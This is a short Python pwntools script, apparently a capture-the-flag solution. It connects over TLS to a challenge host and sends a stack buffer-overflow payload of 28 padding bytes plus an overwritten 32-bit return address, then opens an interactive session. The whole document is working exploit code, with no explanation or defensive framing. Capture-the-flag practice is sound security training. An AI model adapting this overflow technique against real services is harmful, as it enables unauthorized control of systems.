from pwn import *
host="vmrgxn4jo2nykayzfjpege5ek4.env.ctf2.wetolink.com"
r=remote(host, 9997, ssl=True, sni=host)
payload=b'A'*(24+4)
return_address=p32(0x804851B)
payload+=return_address
r.sendline(payload)
r.interactive()